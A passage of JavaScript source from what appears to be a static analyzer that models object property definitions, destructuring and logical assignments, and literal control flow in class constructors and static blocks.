    if (name === 'create') {
      if (args.length === 0) return null;
      const proto = protoEntriesOf(args[0]);
      if (!proto) return null;
      if (args.length === 1) return proto;
      const defined = descriptorEntries(args[1]);
      if (!defined || !extrasInert(2)) return null;
      return [...proto, ...defined];
    }
    if (name === 'defineProperty') {
      if (args.length < 3 || !extrasInert(3)) {
        return null;
      }
      const keyScalar = literalScalar(args[1]);
      const defined = keyScalar && descriptorEntry(
        keyScalar.kind === 'bigint'
          ? String(BigInt(keyScalar.value))
          : String(keyScalar.value), args[2]);
      const target = builtContainerEntries(args[0],
        useAt, matches, (depth || 0) + 1) ||
        targetEntriesFor(args[0], useAt, matches,
          undefined);
      return target && defined
        ? [...target, defined] : null;
    }
    if (name === 'defineProperties') {
      if (args.length < 2 || !extrasInert(2)) {
        return null;
      }
      const defined = descriptorEntries(args[1]);
      const target = builtContainerEntries(args[0],
        useAt, matches, (depth || 0) + 1) ||
        targetEntriesFor(args[0], useAt, matches,
          undefined);
      return target && defined
        ? [...target, ...defined] : null;
    }
    if (name === 'setPrototypeOf') {
      if (args.length < 2 || !extrasInert(2)) {
        return null;
      }
      const proto = protoEntriesOf(args[1]);
      const own = ownBuiltEntries(args[0], useAt,
        matches, (depth || 0) + 1);
      return proto && own ? [...proto, ...own] : null;
    }
    if (['freeze', 'seal', 'preventExtensions']
        .includes(name)) {
      if (args.length === 0 || !extrasInert(1)) {
        return null;
      }
      return builtContainerEntries(args[0], useAt,
        matches, (depth || 0) + 1) ||
        targetEntriesFor(args[0], useAt, matches,
          undefined);
    }
    if (name === 'fromEntries') {
      if (args.length === 0 || !extrasInert(1)) {
        return null;
      }
      const pairs = pairEntries(args[0], matches);
      if (!pairs) return null;
      return pairs.map((pair) => ({
        key: pair.keyScalar.kind === 'bigint'
          ? String(BigInt(pair.keyScalar.value))
          : String(pair.keyScalar.value),
        value: pair.value, inert: pair.inert,
        methodIdentity:
          functionValueIdentity(pair.value),
        keyInert: true
      }));
    }
    if (name === 'getPrototypeOf') {
      if (args.length === 0 || !extrasInert(1)) {
        return null;
      }
      const arg = args[0];
      const argContainer = literalContainer(arg);
      if (argContainer &&
          argContainer.kind === 'object') {
        const proto = argContainer.entries.find(
          (entry) => entry.protoCandidate);
        if (!proto) return [];
        const inner = literalContainer(proto.value);
        return inner && inner.kind === 'object'
          ? withProtoEntries(inner.entries)
          : [{ key: undefined,
              protoValue: proto.value, value: null,
              inert: isInertExpr(proto.value),
              keyInert: true }];
      }
      const argClass = classPartInfo(arg, matches);
      if (argClass && argClass.kind === 'instance') {
        if (argClass.info.ctor &&
            argClass.info.ctor.returnEntries) {
          return null;
        }
        return classProtoEntries(argClass.info,
          argClass.declared, useAt, matches);
      }
      if (argClass && argClass.kind === 'prototype') {
        return classProtoEntries(argClass.info,
          argClass.declared, useAt, matches, 1);
      }
      const innerCall = objectCallOf(arg, matches);
      if (innerCall && innerCall.name === 'create' &&
          innerCall.args.length > 0) {
        return protoEntriesOf(innerCall.args[0]);
      }
      return null;
    }
    return null;
  };
  // The own entries of a built container, its
  // prototype replaced by the caller
  // (setPrototypeOf): only forms whose own entries
  // are definite here.
  const ownBuiltEntries = (part, useAt, matches,
      depth) => {
    if ((depth || 0) > 8) return null;
    const own = ownEntriesFor(part, useAt, matches,
      undefined);
    if (own) return own;
    const objectCall = objectCallOf(part, matches);
    if (!objectCall) return null;
    const { name, args } = objectCall;
    if (name === 'assign' && args.length > 0) {
      const target = ownBuiltEntries(args[0], useAt,
        matches, (depth || 0) + 1);
      if (!target) return null;
      const entries = [...target];
      for (const sourceArg of args.slice(1)) {
        const scalar = literalScalar(sourceArg);
        if (scalar && scalar.kind !== 'string') {
          continue;
        }
        const source = builtContainerEntries(
          sourceArg, useAt, matches,
          (depth || 0) + 1);
        if (!source) return null;
        entries.push(...source.filter((entry) =>
          !entry.protoCandidate &&
          !entry.protoEntry));
      }
      return entries;
    }
    if (name === 'defineProperty' &&
        args.length >= 3) {
      const keyScalar = literalScalar(args[1]);
      const defined = keyScalar && descriptorEntry(
        keyScalar.kind === 'bigint'
          ? String(BigInt(keyScalar.value))
          : String(keyScalar.value), args[2]);
      const target = ownBuiltEntries(args[0], useAt,
        matches, (depth || 0) + 1);
      return target && defined
        ? [...target, defined] : null;
    }
    if (name === 'defineProperties' &&
        args.length >= 2) {
      const defined = descriptorEntries(args[1]);
      const target = ownBuiltEntries(args[0], useAt,
        matches, (depth || 0) + 1);
      return target && defined
        ? [...target, ...defined] : null;
    }
    if (['freeze', 'seal', 'preventExtensions',
        'setPrototypeOf'].includes(name) &&
        args.length > 0) {
      return ownBuiltEntries(args[0], useAt, matches,
        (depth || 0) + 1);
    }
    if (name === 'create' && args.length > 1) {
      return descriptorEntries(args[1]);
    }
    if (name === 'fromEntries' && args.length > 0) {
      return builtContainerEntries(part, useAt,
        matches, (depth || 0) + 1);
    }
    return null;
  };
  // Round-31 متوسط: one literal-assignment statement
  // reader for the static block, the modelled
  // constructor, and top-level class assignments —
  // the direct sisters round 30 left in each: a
  // logical assignment (C.m ??= () => test, this.m
  // ||= …, C.prototype.m &&= …, bracket keys
  // included), a destructuring assignment onto the
  // member ([C.m] = [() => test], ({m: this.m} =
  // {m: () => test}), nested/default/hole forms),
  // and literal control around any of them
  // (if (true) …, if (false) {} else …, try { … }
  // catch {}, a nested block, a literal loop/switch
  // with its break). The conditional value is
  // resolved where the member is selected
  // (logicalDecision above), so a prior foo member
  // a ??= cannot overwrite stays foo. An unknown
  // condition, a computed key, a for-of alias, or
  // any other statement refuses here; the static
  // caller poisons the target it could carry, the
  // constructor caller stays unmodelled whole —
  // the documented dataflow bound, unchanged.
  const assignTargetOf = (trimmed, at, ctx,
      withOp) => {
    const receiver = ctx.kind === 'ctor'
      ? /^this(?![\w$])/.exec(trimmed)
      : ctx.kind === 'top'
        ? new RegExp('^' +
            ctx.className.replace(/\$/g, '\\$') +
            '(?![\\w$])').exec(trimmed)
        : ctx.className
          ? new RegExp('^(?:this|' +
              ctx.className.replace(/\$/g, '\\$') +
              ')(?![\w$])').exec(trimmed)
          : /^this(?![\w$])/.exec(trimmed);
    if (!receiver) return null;
    let pos = receiver[0].length;
    const segments = [];
    while (segments.length < 2) {
      const rest = trimmed.slice(pos);
      const dot =
        /^\s*(?:\?\.\s*|\.\s*)(#?[A-Za-z_$][\w$]*)/
          .exec(rest);
      if (dot) {
        segments.push(dot[1]);
        pos += dot[0].length;
        continue;
      }
      const bracket = /^\s*(?:\?\.)?\s*\[/.exec(rest);
      if (!bracket) break;
      const open = pos + bracket[0].length - 1;
      let depth = 0;
      let close = -1;
      for (let i = open; i < trimmed.length; i++) {
        const c = trimmed[i];
        if (c === '[' || c === '(' || c === '{') {
          depth++;
        } else if (c === ']' || c === ')' ||
            c === '}') {
          depth--;
          if (depth === 0) {
            close = i;
            break;
          }
        }
      }
      if (close === -1) return null;
      const scalar = literalScalar({
        text: trimmed.slice(open + 1, close),
        at: at + open + 1
      });
      if (!scalar) return null;
      segments.push(scalar.kind === 'bigint'
        ? String(BigInt(scalar.value))
        : String(scalar.value));
      pos = close + 1;
    }
    let key;
    let isStatic;
    if (ctx.kind === 'ctor') {
      if (segments.length !== 1) return null;
      key = segments[0];
      isStatic = false;
    } else if (segments.length === 1) {
      key = segments[0];
      isStatic = true;
    } else if (segments.length === 2 &&
        segments[0] === 'prototype') {
      key = segments[1];
      isStatic = false;
    } else {
      return null;
    }
    if (!withOp) {
      return trimmed.slice(pos).trim() === ''
        ? { key, isStatic, length: pos, targetAt: at }
        : null;
    }
    const op = /^\s*(\?\?=|\|\|=|&&=|=(?![=>]))/
      .exec(trimmed.slice(pos));
    if (!op) return null;
    return { key, isStatic,
      op: op[1] === '=' ? null : op[1],
      length: pos + op[0].length, targetAt: at };
  };
  const readPatternAssigns = (pattern, value, ctx,
      matches, depth) => {
    if ((depth || 0) > 8) return null;
    const trimmed = pattern.text.trim();
    const lead = pattern.text.length -
      pattern.text.trimStart().length;
    const patternAt = pattern.at + lead;
    // A default: pattern = value, taken only when
    // the selected value is missing/undefined.
    let bracketDepth = 0;
    for (let i = 0; i < trimmed.length; i++) {
      const c = trimmed[i];
      if (c === '(' || c === '[' || c === '{') {
        bracketDepth++;
      } else if (c === ')' || c === ']' ||
          c === '}') {
        bracketDepth--;
      } else if (c === '=' && bracketDepth === 0 &&
          trimmed[i + 1] !== '>' &&
          trimmed[i + 1] !== '=' &&
          !'=!<>?|&+-*/%^'.includes(trimmed[i - 1])) {
        const base = {
          text: trimmed.slice(0, i), at: patternAt
        };
        const fallback = {
          text: trimmed.slice(i + 1),
          at: patternAt + i + 1
        };
        const missing = !value || value.missing ||
          (value.part &&
            (literalScalar(value.part) || {}).kind ===
              'undefined');
        return readPatternAssigns(base,
          missing ? { part: fallback } : value,
          ctx, matches, (depth || 0) + 1);
      }
    }
    const target = assignTargetOf(trimmed, patternAt,
      ctx, false);
    if (target) {
      if (!value || value.missing) {
        return [{ key: target.key,
          isStatic: target.isStatic, parsed: null,
          valuePart: { text: '0', at: patternAt,
            replacementChar: '0' },
          targetAt: patternAt }];
      }
      return [{ key: target.key,
        isStatic: target.isStatic,
        parsed: value.parsed ||
          functionValueIdentity(value.part),
        valuePart: value.part,
        targetAt: patternAt }];
    }
    if (/^[A-Za-z_$][\w$]*$/.test(trimmed)) {
      return [];
    }
    const valueInert = (part) => isInertExpr(part) ||
      Boolean(functionValueIdentity(part) &&
        functionValueIdentity(part).inert);
    if (trimmed[0] === '[' && isWholeWrapped(trimmed)) {
      const elements = elementList(
        trimmed.slice(1, -1), patternAt + 1);
      let parts = null;
      if (!value || value.missing) {
        parts = elements.map(() => null);
      } else if (value.part) {
        const container = literalContainer(value.part);
        if (container && container.kind === 'array') {
          parts = expandParts(container.parts, 0);
        } else {
          const iterable = literalIterableParts(
            value.part, 0);
          if (iterable &&
              iterable.extras.every((extra) =>
                isInertExpr(extra))) {
            parts = iterable.parts;
          }
        }
      }
      if (!parts) return null;
      const assigns = [];
      for (let i = 0; i < elements.length; i++) {
        const element = elements[i];
        if (isHole(element)) {
          if (parts[i] && !valueInert(parts[i])) {
            return null;
          }
          continue;
        }
        if (/^\s*\.\.\./.test(element.text)) {
          const rest = element.text.trim().slice(3)
            .trim();
          if (!/^[A-Za-z_$][\w$]*$/.test(rest)) {
            return null;
          }
          if (!parts.slice(i).every((part) =>
              !part || valueInert(part))) {
            return null;
          }
          break;
        }
        const sub = readPatternAssigns(element,
          parts[i] ? { part: parts[i] }
            : { missing: true },
          ctx, matches, (depth || 0) + 1);
        if (!sub) return null;
        assigns.push(...sub);
      }
      return assigns;
    }
    if (trimmed[0] === '{' && isWholeWrapped(trimmed)) {
      const entries = splitParts(
        trimmed.slice(1, -1), patternAt + 1);
      let byKey = new Map();
      let protoEntry = null;
      if (value && !value.missing) {
        if (!value.part) return null;
        const container = literalContainer(value.part);
        if (!container || container.kind !== 'object' ||
            container.entries.some((entry) =>
              entry.unknown)) {
          return null;
        }
        for (const entry of container.entries) {
          if (entry.protoCandidate) {
            protoEntry = entry;
          } else {
            byKey.set(entry.key, entry);
          }
        }
      }
      const assigns = [];
      for (const entryPart of entries) {
        const entryText = entryPart.text.trim();
        if (entryText === '') continue;
        const entryLead = entryPart.text.length -
          entryPart.text.trimStart().length;
        const entryAt = entryPart.at + entryLead;
        if (entryText.startsWith('...')) {
          const rest = entryText.slice(3).trim();
          if (!/^[A-Za-z_$][\w$]*$/.test(rest)) {
            return null;
          }
          continue;
        }
        let colon = -1;
        let entryDepth = 0;
        for (let i = 0; i < entryText.length; i++) {
          const c = entryText[i];
          if (c === '(' || c === '[' || c === '{') {
            entryDepth++;
          } else if (c === ')' || c === ']' ||
              c === '}') {
            entryDepth--;
          } else if (c === ':' && entryDepth === 0) {
            colon = i;
            break;
          }
        }
        let key;
        let subPattern;
        if (colon === -1) {
          if (!/^[A-Za-z_$][\w$]*$/.test(entryText) &&
              !/^[A-Za-z_$][\w$]*\s*=/.test(entryText)) {
            return null;
          }
          key = entryText.match(
            /^[A-Za-z_$][\w$]*/)[0];
          subPattern = { text: entryText, at: entryAt };
        } else {
          const keyText = entryText.slice(0, colon)
            .trim();
          if (/^[A-Za-z_$][\w$]*$/.test(keyText)) {
            key = keyText;
          } else if (keyText[0] === '[' &&
              isWholeWrapped(keyText)) {
            const scalar = literalScalar({
              text: keyText.slice(1, -1),
              at: entryAt + entryText.indexOf('[') + 1
            });
            if (!scalar) return null;
            key = String(scalar.value);
          } else if (keyText === '') {
            key = literalBodies(sourceText
              ? sourceText.slice(entryAt,
                  entryAt + colon)
              : '')[0];
            if (key === undefined) return null;
          } else {
            const scalar = literalScalar({
              text: keyText, at: entryAt
            });
            if (!scalar) return null;
            key = String(scalar.value);
          }
          subPattern = {
            text: entryText.slice(colon + 1),
            at: entryAt + colon + 1
          };
        }
        const selected = key === '__proto__' &&
            protoEntry
          ? protoEntry : byKey.get(key);
        const sub = readPatternAssigns(subPattern,
          selected
            ? { part: selected.value,
                parsed: selected.methodIdentity }
            : { missing: true },
          ctx, matches, (depth || 0) + 1);
        if (!sub) return null;
        assigns.push(...sub);
      }
      for (const entry of byKey.values()) {
        if (!entry.inert &&
            !(entry.methodIdentity &&
              identityInert(entry.methodIdentity))) {
          return null;
        }
      }
      return assigns;
    }
    return null;
  };
  const readAssignExpr = (stmt, ctx, matches,
      depth) => {
    const trimmed = stmt.text.trim();
    const lead = stmt.text.length -
      stmt.text.trimStart().length;
    const stmtAt = stmt.at + lead;
    const target = assignTargetOf(trimmed, stmtAt,
      ctx, true);
    if (target) {
      const valuePart = {
        text: trimmed.slice(target.length),
        at: stmtAt + target.length
      };
      const assign = { key: target.key,
        isStatic: target.isStatic,
        parsed: functionValueIdentity(valuePart),
        valuePart, targetAt: stmtAt };
      if (target.op) assign.logicalOp = target.op;
      return { assigns: [assign] };
    }
    // Destructuring assignment: [C.m] = [() => test]
    // and its parenthesized object twin.
    if (trimmed[0] === '[') {
      let bracketDepth = 0;
      let close = -1;
      for (let i = 0; i < trimmed.length; i++) {
        const c = trimmed[i];
        if (c === '[' || c === '(' || c === '{') {
          bracketDepth++;
        } else if (c === ']' || c === ')' ||
            c === '}') {
          bracketDepth--;
          if (bracketDepth === 0) {
            close = i;
            break;
          }
        }
      }
      const eq = close === -1 ? null
        : /^\s*=(?![=>])/.exec(trimmed.slice(close + 1));
      if (eq) {
        const assigns = readPatternAssigns(
          { text: trimmed.slice(0, close + 1),
            at: stmtAt },
          { part: {
              text: trimmed.slice(
                close + 1 + eq[0].length),
              at: stmtAt + close + 1 + eq[0].length
            } },
          ctx, matches, 0);
        return assigns ? { assigns } : null;
      }
    }
    if (trimmed.startsWith('({')) {
      let bracketDepth = 0;
      let close = -1;
      for (let i = 1; i < trimmed.length; i++) {
        const c = trimmed[i];
        if (c === '[' || c === '(' || c === '{') {
          bracketDepth++;
        } else if (c === ']' || c === ')' ||
            c === '}') {
          bracketDepth--;
          if (bracketDepth === 0) {
            close = i;
            break;
          }
        }
      }
      const eq = close === -1 ? null
        : /^\s*=(?![=>])/.exec(trimmed.slice(close + 1));
      if (eq) {
        let rhs = trimmed.slice(close + 1 + eq[0].length);
        let rhsAt = stmtAt + close + 1 + eq[0].length;
        if (rhs.trimEnd().endsWith(')') &&
            isWholeWrapped('(' + rhs.trim())) {
          const rhsLead = rhs.length -
            rhs.trimStart().length;
          rhs = rhs.trim().slice(0, -1);
          rhsAt += rhsLead;
        }
        const assigns = readPatternAssigns(
          { text: trimmed.slice(1, close + 1),
            at: stmtAt + 1 },
          { part: { text: rhs, at: rhsAt } },
          ctx, matches, 0);
        return assigns ? { assigns } : null;
      }
    }
    // Object.assign/defineProperty/defineProperties
    // onto the member's owner, in statement position.
    const objectCall = objectCallOf(
      { text: trimmed, at: stmtAt }, matches);
    if (objectCall &&
        ['assign', 'defineProperty',
          'defineProperties'].includes(objectCall.name) &&
        objectCall.args.length > 0) {
      const targetText = objectCall.args[0].text
        .trim();
      let isStatic = null;
      if (ctx.kind === 'ctor') {
        if (targetText === 'this') isStatic = false;
      } else {
        const owner = ctx.kind === 'top'
          ? ctx.className
          : ctx.className
            ? '(?:this|' + ctx.className + ')'
            : 'this';
        if (new RegExp('^' + owner + '$')
            .test(targetText)) {
          isStatic = true;
        } else if (new RegExp('^' + owner +
            '\\s*(?:\\.\\s*prototype|\\[\\s*(?:\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}\\s*)?\\])$')
            .test(targetText)) {
          if (targetText.includes('[')) {
            const open = targetText.indexOf('[');
            const scalar = literalScalar({
              text: targetText.slice(open + 1, -1),
              at: objectCall.args[0].at +
                objectCall.args[0].text.indexOf('[') + 1
            });
            if (!scalar ||
                String(scalar.value) !== 'prototype') {
              return null;
            }
          }
          isStatic = false;
        }
      }
      if (isStatic === null) return null;
      const assigns = [];
      const pushEntry = (entry) => {
        if (entry.unknown ||
            entry.key === undefined) {
          assigns.push({ key: undefined, isStatic,
            parsed: null, valuePart: null,
            unknownValue: true, targetAt: stmtAt });
          return;
        }
        assigns.push({ key: entry.key, isStatic,
          parsed: entry.methodIdentity || null,
          valuePart: entry.value || null,
          targetAt: stmtAt });
      };
      if (objectCall.name === 'assign') {
        if (objectCall.args.length < 2) return null;
        for (const sourceArg of
            objectCall.args.slice(1)) {
          const scalar = literalScalar(sourceArg);
          if (scalar && scalar.kind !== 'string') {
            continue;
          }
          const source = builtContainerEntries(
            sourceArg, stmtAt, matches, 0);
          if (!source) return null;
          for (const entry of source) {
            if (!entry.protoCandidate) pushEntry(entry);
          }
        }
        return { assigns };
      }
      if (objectCall.name === 'defineProperty') {
        if (objectCall.args.length < 3 ||
            !objectCall.args.slice(3).every((arg) =>
              isInertExpr(arg))) {
          return null;
        }
        const keyScalar = literalScalar(
          objectCall.args[1]);
        const defined = keyScalar && descriptorEntry(
          keyScalar.kind === 'bigint'
            ? String(BigInt(keyScalar.value))
            : String(keyScalar.value),
          objectCall.args[2]);
        if (!defined) return null;
        pushEntry(defined);
        return { assigns };
      }
      if (objectCall.args.length < 2 ||
          !objectCall.args.slice(2).every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      const defined = descriptorEntries(
        objectCall.args[1]);
      if (!defined) return null;
      for (const entry of defined) pushEntry(entry);
      return { assigns };
    }
    return null;
  };
  const readAssignStatements = (statements, ctx,
      matches, depth) => {
    // Merge an else/catch/finally orphan split from
    // its if/try by the semicolon splitter.
    const merged = [];
    for (const statement of statements) {
      if ((/^\s*(?:else|catch|finally)(?![\w$])/
          .test(statement.text) ||
          (/^\s*}\s*while(?![\w$])/
            .test(statement.text) && merged.length &&
           /^\s*do(?![\w$])/
             .test(merged[merged.length - 1].text))) &&
          merged.length) {
        const prev = merged[merged.length - 1];
        merged[merged.length - 1] = {
          text: prev.text + ';' + statement.text,
          at: prev.at
        };
      } else {
        merged.push(statement);
      }
    }
    const assigns = [];
    for (const statement of merged) {
      const read = readAssignStatement(statement,
        ctx, matches, depth);
      if (!read) return null;
      assigns.push(...read.assigns);
      if (read.done || read.break || read.continue) {
        return { assigns, done: read.done,
          returnEntries: read.returnEntries,
          break: read.break, continue: read.continue };
      }
    }
    return { assigns };
  };
  const readAssignStatement = (stmt, ctx, matches,
      depth) => {
    if ((depth || 0) > 8) return null;
    const trimmed = stmt.text.trim();
    const lead = stmt.text.length -
      stmt.text.trimStart().length;
    const stmtAt = stmt.at + lead;
    if (trimmed === '') return { assigns: [] };
    if (/^break(?:\s+[A-Za-z_$][\w$]*)?$/
        .test(trimmed)) {
      return { assigns: [], break: true };
    }
    if (/^continue(?:\s+[A-Za-z_$][\w$]*)?$/
        .test(trimmed)) {
      return { assigns: [], continue: true };
    }
    if (!/^(?:const|let|var|for|while|do|if|try|switch|return|throw)(?![\w$])/
        .test(trimmed)) {
      const commaParts = splitParts(trimmed, stmtAt);
      if (commaParts.length > 1) {
        const assigns = [];
        for (const part of commaParts) {
          const read = readAssignStatement(part, ctx,
            matches, (depth || 0) + 1);
          if (!read) return null;
          assigns.push(...read.assigns);
          if (read.done || read.break ||
              read.continue) {
            return { assigns, done: read.done,
              returnEntries: read.returnEntries,
              break: read.break,
              continue: read.continue };
          }
        }
        return { assigns };
      }
    }
    const matchingClose = (openIdx) => {
      let bracketDepth = 0;
      for (let i = openIdx; i < trimmed.length; i++) {
        const c = trimmed[i];
        if (c === '(' || c === '[' || c === '{') {
          bracketDepth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          bracketDepth--;
          if (bracketDepth === 0) return i;
        }
      }
      return -1;
    };
    const readBranch = (part) => {
      const branchTrimmed = part.text.trim();
      if (branchTrimmed[0] === '{' &&
          isWholeWrapped(branchTrimmed)) {
        const branchLead = part.text.length -
          part.text.trimStart().length;
        return readAssignStatements(
          splitStatements(
            branchTrimmed.slice(1, -1),
            part.at + branchLead + 1),
          ctx, matches, (depth || 0) + 1);
      }
      return readAssignStatement(part, ctx, matches,
        (depth || 0) + 1);
    };
    // A return, modelled in the constructor only:
    // empty/this/a primitive literal leaves the
    // instance the assigns built; a built container
    // or a plain identity value replaces it whole.
    const ret = /^return(?![\w$])/.exec(trimmed);
    if (ret) {
      if (ctx.kind !== 'ctor') return null;
      const expr = {
        text: trimmed.slice(ret[0].length),
        at: stmtAt + ret[0].length
      };
      const exprTrimmed = expr.text.trim();
      if (exprTrimmed === '' || exprTrimmed === 'this' ||
          literalScalar(expr)) {
        return { assigns: [], done: true,
          returnEntries: null };
      }
      const entries = builtContainerEntries(expr,
        stmtAt, matches, 0);
      if (entries) {
        return { assigns: [], done: true,
          returnEntries: entries };
      }
      if (isAtom(exprTrimmed) &&
          isInertExpr(expr)) {
        return { assigns: [], done: true,
          returnEntries: [{ key: undefined,
            protoValue: expr, value: null,
            inert: true, keyInert: true }] };
      }
      return null;
    }
    if (ctx.kind === 'ctor' &&
        /^super\s*\(/.test(trimmed)) {
      const open = trimmed.indexOf('(');
      const call = callArgsAfter(stmtAt + open,
        matches);
      if (!call ||
          call.end !== stmtAt + trimmed.length ||
          !call.args.every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      return { assigns: [] };
    }
    // A nested block.
    if (trimmed[0] === '{' && isWholeWrapped(trimmed)) {
      return readAssignStatements(
        splitStatements(trimmed.slice(1, -1),
          stmtAt + 1),
        ctx, matches, (depth || 0) + 1);
    }
    // if (literal) … else …
    const ifHead = /^if\s*\(/.exec(trimmed);
    if (ifHead) {
      const open = ifHead[0].length - 1;
      const close = matchingClose(open);
      if (close === -1) return null;
      const cond = {
        text: trimmed.slice(open + 1, close),
        at: stmtAt + open + 1
      };
      const known = truthiness(cond);
      if (!known) return null;
      const rest = trimmed.slice(close + 1);
      let elseAt = -1;
      let bracketDepth = 0;
      for (let i = 0; i < rest.length; i++) {
        const c = rest[i];
        if (c === '(' || c === '[' || c === '{') {
          bracketDepth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          bracketDepth--;
        } else if (bracketDepth === 0 &&
            rest.startsWith('else', i) &&
            !/[\w$]/.test(rest[i - 1] || '') &&
            !/[\w$]/.test(rest[i + 4] || '')) {
          elseAt = i;
          break;
        }
      }
      const thenPart = {
        text: elseAt === -1 ? rest
          : rest.slice(0, elseAt).replace(/;\s*$/, ''),
        at: stmtAt + close + 1
      };
      const elsePart = elseAt === -1 ? null : {
        text: rest.slice(elseAt + 4),
        at: stmtAt + close + 1 + elseAt + 4
      };
      const selected = known.truthy
        ? thenPart : elsePart;
      if (!selected) return { assigns: [] };
      return readBranch(selected);
    }
    // try { … } catch { … } finally { … }: the
    // modelled try body runs; the catch body is
    // not reached by a modelled assignment, and
    // the finally body always runs after it.
    const tryHead = /^try\s*\{/.exec(trimmed);
    if (tryHead) {
      const open = tryHead[0].length - 1;
      const close = matchingClose(open);
      if (close === -1) return null;
      const body = readAssignStatements(
        splitStatements(trimmed.slice(open + 1, close),
          stmtAt + open + 1),
        ctx, matches, (depth || 0) + 1);
      if (!body) return null;
      let rest = trimmed.slice(close + 1);
      let restAt = stmtAt + close + 1;
      let finallyRead = null;
      while (rest.trim() !== '') {
        const catchHead =
          /^\s*catch\s*(?:\([^)]*\))?\s*\{/.exec(rest);
        const finallyHead =
          /^\s*finally\s*\{/.exec(rest);
        const head = catchHead || finallyHead;
        if (!head) return null;
        const blockOpen = head[0].length - 1;
        let bracketDepth = 0;
        let blockClose = -1;
        for (let i = blockOpen; i < rest.length; i++) {
          const c = rest[i];
          if (c === '(' || c === '[' || c === '{') {
            bracketDepth++;
          } else if (c === ')' || c === ']' ||
              c === '}') {
            bracketDepth--;
            if (bracketDepth === 0) {
              blockClose = i;
              break;
            }
          }
        }
        if (blockClose === -1) return null;
        if (finallyHead) {
          finallyRead = readAssignStatements(
            splitStatements(
              rest.slice(blockOpen + 1, blockClose),
              restAt + blockOpen + 1),
            ctx, matches, (depth || 0) + 1);
          if (!finallyRead) return null;
        }
        rest = rest.slice(blockClose + 1);
        restAt += blockClose + 1;
      }
      if (body.done && body.returnEntries) {
        return body;
      }
      if (finallyRead) {
        return { assigns: [...body.assigns,
            ...finallyRead.assigns],
          done: body.done || finallyRead.done,
          returnEntries: finallyRead.returnEntries ||
            body.returnEntries,
          break: body.break || finallyRead.break,
          continue: body.continue ||
            finallyRead.continue };
      }
      return body;
    }
    // A literal loop with its break: while (true)
    // { …; break; }, do { … } while (false),
    // for (;;) { …; break; }. A for-of/in alias
    // stays the documented bound.
    const whileHead = /^while\s*\(/.exec(trimmed);
    const doHead = /^do(?![\w$])\s*/.exec(trimmed);
    const forHead = /^for\s*\(/.exec(trimmed);
    if (whileHead || doHead || forHead) {
      let bodyPart = null;
      let runs = null;
      if (doHead) {
        const rest = trimmed.slice(doHead[0].length);
        if (rest[0] !== '{') return null;
        let bracketDepth = 0;
        let close = -1;
        for (let i = 0; i < rest.length; i++) {
          const c = rest[i];
          if (c === '(' || c === '[' || c === '{') {
            bracketDepth++;
          } else if (c === ')' || c === ']' ||
              c === '}') {
            bracketDepth--;
            if (bracketDepth === 0) {
              close = i;
              break;
            }
          }
        }
        if (close === -1) return null;
        bodyPart = { text: rest.slice(0, close + 1),
          at: stmtAt + doHead[0].length };
        runs = true;
      } else {
        const head = whileHead || forHead;
        const open = head[0].length - 1;
        const close = matchingClose(open);
        if (close === -1) return null;
        const inside = trimmed.slice(open + 1, close);
        if (whileHead) {
          const known = truthiness({
            text: inside, at: stmtAt + open + 1
          });
          if (!known) return null;
          runs = known.truthy;
        } else {
          const clauses = splitParts(inside,
            stmtAt + open + 1);
          // splitParts splits on commas, not the
          // for-header semicolons: re-split by hand.
          const semis = [];
          let bracketDepth = 0;
          let start = 0;
          for (let i = 0; i < inside.length; i++) {
            const c = inside[i];
            if (c === '(' || c === '[' || c === '{') {
              bracketDepth++;
            } else if (c === ')' || c === ']' ||
                c === '}') {
              bracketDepth--;
            } else if (c === ';' &&
                bracketDepth === 0) {
              semis.push(inside.slice(start, i));
              start = i + 1;
            }
          }
          semis.push(inside.slice(start));
          void clauses;
          if (semis.length !== 3) return null;
          const init = semis[0].trim();
          const cond = semis[1].trim();
          const update = semis[2].trim();
          if ((init !== '' &&
              !isInertExpr({ text: semis[0],
                at: stmtAt + open + 1 })) ||
              (update !== '' &&
              !isInertExpr({ text: semis[2],
                at: stmtAt + open + 1 }))) {
            return null;
          }
          if (cond === '') {
            runs = true;
          } else {
            const known = truthiness({
              text: semis[1], at: stmtAt + open + 1
            });
            if (!known) return null;
            runs = known.truthy;
          }
        }
        bodyPart = {
          text: trimmed.slice(close + 1),
          at: stmtAt + close + 1
        };
      }
      if (!runs) return { assigns: [] };
      const bodyTrimmed = bodyPart.text.trim();
      if (bodyTrimmed[0] !== '{' ||
          !isWholeWrapped(bodyTrimmed)) {
        return null;
      }
      const read = readBranch(bodyPart);
      // A do body runs once whatever its condition,
      // break or none; while/for need the break
      // that lets the use after the loop run.
      if (!read || (!read.break && !doHead)) {
        return null;
      }
      return { assigns: read.assigns,
        done: read.done,
        returnEntries: read.returnEntries };
    }
    // switch (literal) { case literal: …; break; }
    const switchHead = /^switch\s*\(/.exec(trimmed);
    if (switchHead) {
      const open = switchHead[0].length - 1;
      const close = matchingClose(open);
      if (close === -1) return null;
      const condScalar = literalScalar({
        text: trimmed.slice(open + 1, close),
        at: stmtAt + open + 1
      });
      if (!condScalar) return null;
      const rest = trimmed.slice(close + 1).trim();
      if (rest[0] !== '{' || !isWholeWrapped(rest)) {
        return null;
      }
      const restAt = stmtAt + trimmed.indexOf(rest);
      const inside = rest.slice(1, -1);
      const segments = [];
      let bracketDepth = 0;
      let segmentStart = -1;
      let segmentLabel = null;
      for (let i = 0; i <= inside.length; i++) {
        const c = inside[i] || '';
        if (c === '(' || c === '[' || c === '{') {
          bracketDepth++;
        } else if (c === ')' || c === ']' ||
            c === '}') {
          bracketDepth--;
        }
        const label = bracketDepth === 0 &&
          (inside.startsWith('case', i) ||
           inside.startsWith('default', i)) &&
          !/[\w$]/.test(inside[i - 1] || '')
          ? /^(case|default)(?![\w$])[^:]*:/
              .exec(inside.slice(i))
          : null;
        if (label || i === inside.length) {
          if (segmentStart !== -1) {
            segments.push({ label: segmentLabel,
              text: inside.slice(segmentStart, i),
              at: restAt + 1 + segmentStart });
          } else if (inside.slice(0, i).trim() !== '') {
            return null;
          }
          if (label) {
            segmentLabel = label[0];
            segmentStart = i + label[0].length;
            i += label[0].length - 1;
          }
        }
      }
      let selected = -1;
      let fallback = -1;
      for (let i = 0; i < segments.length; i++) {
        const label = segments[i].label;
        if (/^default/.test(label)) {
          fallback = i;
          continue;
        }
        const caseExpr = label.slice(4, -1);
        const caseScalar = literalScalar({
          text: caseExpr, at: segments[i].at
        });
